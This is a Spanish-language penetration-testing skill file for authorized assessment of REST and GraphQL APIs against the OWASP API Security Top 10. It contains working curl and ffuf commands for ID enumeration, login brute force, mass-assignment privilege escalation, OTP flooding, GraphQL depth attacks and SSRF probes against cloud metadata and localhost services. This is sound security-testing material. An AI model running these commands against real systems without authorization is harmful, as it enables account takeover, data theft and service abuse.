---
name: pruebas-de-seguridad-de-api-con-owasp-top-10
description: Evalúa sistemáticamente endpoints de API REST, GraphQL y gRPC frente al OWASP
  API Security Top 10 (2023) usando Burp Suite y Postman para pruebas automatizadas y manuales.
  Úsese durante pruebas de penetración autorizadas de API, antes de desplegar nuevos endpoints en producción,
  o al validar controles de puerta de enlace de API y limitación de tasa.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- seguridad-de-api
- owasp
- api-rest
- graphql
- burpsuite
- postman
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Pruebas de Seguridad de API con OWASP Top 10

## Cuándo Usar

- Durante compromisos autorizados de pruebas de penetración de API
- Al evaluar API REST, GraphQL o gRPC en busca de vulnerabilidades de seguridad
- Antes de desplegar nuevos endpoints de API en entornos de producción
- Al revisar la postura de seguridad de la API frente al OWASP API Security Top 10 (2023)
- Para validar los controles de seguridad de la puerta de enlace de API y la eficacia de la limitación de tasa

## Requisitos Previos

- **Autorización**: Documento de alcance escrito que cubra todos los endpoints de API que se van a probar
- **Burp Suite Professional**: Para interceptar y modificar solicitudes de API
- **Postman**: Para organizar y ejecutar colecciones de pruebas de API
- **ffuf**: Para fuzzing de endpoints y parámetros de API
- **curl/httpie**: Clientes HTTP de línea de comandos para pruebas manuales
- **Documentación de API**: Especificación Swagger/OpenAPI, esquema GraphQL o documentación de API
- **jq**: Procesador JSON para analizar respuestas de API (`apt install jq`)

## Flujo de Trabajo

### Paso 1: Descubrir y Mapear Endpoints de API

Enumere todos los endpoints de API disponibles y comprenda la superficie de la API.

```bash
# If OpenAPI/Swagger spec is available, download it
curl -s "https://api.target.example.com/swagger.json" | jq '.paths | keys[]'
curl -s "https://api.target.example.com/v2/api-docs" | jq '.paths | keys[]'
curl -s "https://api.target.example.com/openapi.yaml"

# Fuzz for API endpoints
ffuf -u "https://api.target.example.com/api/v1/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,301,401,403,405 \
  -fc 404 \
  -H "Content-Type: application/json" \
  -o api-enum.json -of json

# Fuzz for API versions
for v in v1 v2 v3 v4 beta internal admin; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.target.example.com/api/$v/users")
  echo "$v: $status"
done

# Check for GraphQL endpoint
for path in graphql graphiql playground query gql; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}' \
    "https://api.target.example.com/$path")
  echo "$path: $status"
done
```

### Paso 2: Probar API1 - Autorización Rota a Nivel de Objeto (BOLA)

Pruebe si los usuarios pueden acceder a objetos pertenecientes a otros usuarios manipulando los ID.

```bash
# Authenticate as User A and get their resources
TOKEN_A="Bearer eyJhbGciOiJIUzI1NiIs..."
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users/101/orders" | jq .

# Try accessing User B's resources with User A's token
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users/102/orders" | jq .

# Fuzz object IDs with Burp Intruder or ffuf
ffuf -u "https://api.target.example.com/api/v1/orders/FUZZ" \
  -w <(seq 1 1000) \
  -H "Authorization: $TOKEN_A" \
  -mc 200 -t 10 -rate 50

# Test IDOR with different ID formats
# Numeric: /users/102
# UUID: /users/550e8400-e29b-41d4-a716-446655440000
# Encoded: /users/MTAy (base64)
```

### Paso 3: Probar API2 - Autenticación Rota

Evalúe los mecanismos de autenticación en busca de debilidades.

```bash
# Test for missing authentication
curl -s "https://api.target.example.com/api/v1/users" | jq .

# Test JWT token vulnerabilities
# Decode JWT without verification
echo "eyJhbGciOiJIUzI1NiIs..." | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Test "alg: none" attack
# Header: {"alg":"none","typ":"JWT"}
# Create unsigned token with modified claims

# Test brute-force protection on login
ffuf -u "https://api.target.example.com/api/v1/auth/login" \
  -X POST -H "Content-Type: application/json" \
  -d '{"email":"admin@target.com","password":"FUZZ"}' \
  -w /usr/share/seclists/Passwords/Common-Credentials/top-1000.txt \
  -mc 200 -t 5 -rate 10

# Test password reset flow
curl -s -X POST "https://api.target.example.com/api/v1/auth/reset" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@target.com"}'

# Check if token is in response body instead of email only
```

### Paso 4: Probar API3 - Autorización Rota a Nivel de Propiedad de Objeto

Pruebe si existen vulnerabilidades de exposición excesiva de datos y asignación masiva.

```bash
# Check for excessive data in responses
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users/101" | jq .
# Look for: password hashes, SSNs, internal IDs, admin flags, PII

# Test mass assignment - try adding admin properties
curl -s -X PUT \
  -H "Authorization: $TOKEN_A" \
  -H "Content-Type: application/json" \
  -d '{"name":"Test User","role":"admin","is_admin":true}' \
  "https://api.target.example.com/api/v1/users/101" | jq .

# Test with PATCH method
curl -s -X PATCH \
  -H "Authorization: $TOKEN_A" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin","balance":999999}' \
  "https://api.target.example.com/api/v1/users/101" | jq .

# Check if filtering parameters expose more data
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users/101?fields=all" | jq .
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users/101?include=password,ssn" | jq .
```

### Paso 5: Probar API4/API6 - Limitación de Tasa y Acceso Sin Restricciones a Flujos Sensibles

Verifique la limitación de tasa y los controles de consumo de recursos.

```bash
# Test rate limiting on authentication endpoint
for i in $(seq 1 100); do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    -d '{"email":"test@test.com","password":"wrong"}' \
    "https://api.target.example.com/api/v1/auth/login")
  echo "Attempt $i: $status"
  if [ "$status" == "429" ]; then
    echo "Rate limited at attempt $i"
    break
  fi
done

# Test for unrestricted resource consumption
# Large pagination
curl -s -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/users?limit=100000&offset=0" | jq '. | length'

# GraphQL depth/complexity attack
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: $TOKEN_A" \
  -d '{"query":"{ users { friends { friends { friends { friends { name } } } } } }"}' \
  "https://api.target.example.com/graphql"

# Test SMS/email flooding via OTP endpoint
for i in $(seq 1 20); do
  curl -s -X POST -H "Content-Type: application/json" \
    -d '{"phone":"+1234567890"}' \
    "https://api.target.example.com/api/v1/auth/send-otp"
done
```

### Paso 6: Probar API5 - Autorización Rota a Nivel de Función

Verifique si existe escalada de privilegios a través de endpoints administrativos.

```bash
# Test admin endpoints with regular user token
ADMIN_ENDPOINTS=(
  "/api/v1/admin/users"
  "/api/v1/admin/settings"
  "/api/v1/admin/logs"
  "/api/v1/internal/config"
  "/api/v1/users?role=admin"
  "/api/v1/admin/export"
)

for endpoint in "${ADMIN_ENDPOINTS[@]}"; do
  for method in GET POST PUT DELETE; do
    status=$(curl -s -o /dev/null -w "%{http_code}" \
      -X "$method" \
      -H "Authorization: $TOKEN_A" \
      -H "Content-Type: application/json" \
      "https://api.target.example.com$endpoint")
    if [ "$status" != "403" ] && [ "$status" != "401" ] && [ "$status" != "404" ]; then
      echo "POTENTIAL ISSUE: $method $endpoint returned $status"
    fi
  done
done

# Test HTTP method switching
# If GET /admin/users returns 403, try:
curl -s -X POST -H "Authorization: $TOKEN_A" \
  "https://api.target.example.com/api/v1/admin/users"
```

### Paso 7: Probar API7-API10 - SSRF, Configuración Incorrecta, Inventario y Consumo Inseguro

```bash
# API7: Server-Side Request Forgery
curl -s -X POST -H "Authorization: $TOKEN_A" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/"}' \
  "https://api.target.example.com/api/v1/fetch-url"

curl -s -X POST -H "Authorization: $TOKEN_A" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url":"http://127.0.0.1:6379/"}' \
  "https://api.target.example.com/api/v1/webhooks"

# API8: Security Misconfiguration
# Check CORS policy
curl -s -I -H "Origin: https://evil.example.com" \
  "https://api.target.example.com/api/v1/users" | grep -i "access-control"

# Check for verbose error messages
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"invalid": "data' \
  "https://api.target.example.com/api/v1/users"

# Check security headers
curl -s -I "https://api.target.example.com/api/v1/health" | grep -iE \
  "(x-frame|x-content|strict-transport|content-security|x-xss)"

# API9: Improper Inventory Management
# Test deprecated API versions
for v in v0 v1 v2 v3; do
  curl -s -o /dev/null -w "$v: %{http_code}\n" \
    "https://api.target.example.com/api/$v/users"
done

# API10: Unsafe Consumption of APIs
# Test if the API blindly trusts third-party data
# Check webhook/callback implementations for injection
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| **BOLA (API1)** | Autorización rota a nivel de objeto: acceso a objetos pertenecientes a otros usuarios |
| **Autenticación Rota (API2)** | Mecanismos de autenticación débiles que permiten relleno de credenciales o manipulación de tokens |
| **BOPLA (API3)** | Autorización rota a nivel de propiedad de objeto: exposición excesiva de datos o asignación masiva |
| **Consumo de Recursos Sin Restricciones (API4)** | Ausencia de limitación de tasa que permite ataques DoS o de fuerza bruta |
| **Autorización Rota a Nivel de Función (API5)** | Usuarios normales que acceden a funciones de API de nivel de administrador |
| **SSRF (API7)** | Falsificación de solicitudes del lado del servidor mediante parámetros de API que aceptan URL |
| **Configuración Incorrecta de Seguridad (API8)** | Encabezados de seguridad faltantes, errores detallados, CORS permisivo |
| **Inventario Inadecuado (API9)** | Endpoints de API no documentados, obsoletos o en la sombra dejados expuestos |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Interceptación, escaneo y pruebas manuales de API |
| **Postman** | Gestión de colecciones de API y ejecución automatizada de pruebas |
| **ffuf** | Fuzzing de endpoints y parámetros de API |
| **Kiterunner** | Descubrimiento de endpoints de API usando patrones comunes de rutas de API |
| **jwt_tool** | Análisis, manipulación y automatización de ataques de tokens JWT |
| **GraphQL Voyager** | Visualización de esquemas GraphQL y análisis de introspección |
| **Arjun** | Descubrimiento de parámetros HTTP para endpoints de API |

## Escenarios Comunes

### Escenario 1: BOLA en API de Comercio Electrónico
El Usuario A puede acceder a los detalles del pedido del Usuario B cambiando el ID de pedido en `/api/v1/orders/{id}`. La API solo verifica la autenticación pero no la autorización a nivel de objeto.

### Escenario 2: Asignación Masiva en Perfil de Usuario
El endpoint de actualización de usuario acepta un campo `role` en el cuerpo JSON. Al agregar `"role":"admin"` a una solicitud de actualización de perfil, un usuario normal escala a privilegios de administrador.

### Escenario 3: Omisión mediante Versión Obsoleta de API
El endpoint `/api/v2/users` tiene una limitación de tasa adecuada, pero `/api/v1/users` (todavía activo) no tiene limitación de tasa. Los atacantes usan la versión antigua para aplicar fuerza bruta a las credenciales.

### Escenario 4: Fuga de Datos por Introspección GraphQL
La introspección de GraphQL está habilitada en producción, exponiendo todo el esquema, incluidas las consultas internas, mutaciones y nombres de campos confidenciales que no se utilizan en el frontend.

## Formato de Salida

```
## API Security Assessment Report

**Target**: api.target.example.com
**API Type**: REST (OpenAPI 3.0)
**Assessment Date**: 2024-01-15
**OWASP API Security Top 10 (2023) Coverage**

| Risk | Status | Severity | Details |
|------|--------|----------|---------|
| API1: BOLA | VULNERABLE | Critical | /api/v1/orders/{id} - IDOR confirmed |
| API2: Broken Auth | VULNERABLE | High | No rate limit on /auth/login |
| API3: BOPLA | VULNERABLE | High | User role modifiable via mass assignment |
| API4: Resource Consumption | VULNERABLE | Medium | No pagination limit enforced |
| API5: Function Level Auth | PASS | - | Admin endpoints properly restricted |
| API6: Unrestricted Sensitive Flows | VULNERABLE | Medium | OTP endpoint lacks rate limiting |
| API7: SSRF | PASS | - | URL parameters properly validated |
| API8: Misconfiguration | VULNERABLE | Medium | Verbose stack traces in error responses |
| API9: Improper Inventory | VULNERABLE | Low | API v1 still accessible without docs |
| API10: Unsafe Consumption | NOT TESTED | - | No third-party API integrations found |

### Critical Finding: BOLA on Orders API
Authenticated users can access any order by iterating order IDs.
Tested range: 1-1000, 847 valid orders accessible.
PII exposure: names, addresses, payment details.
```
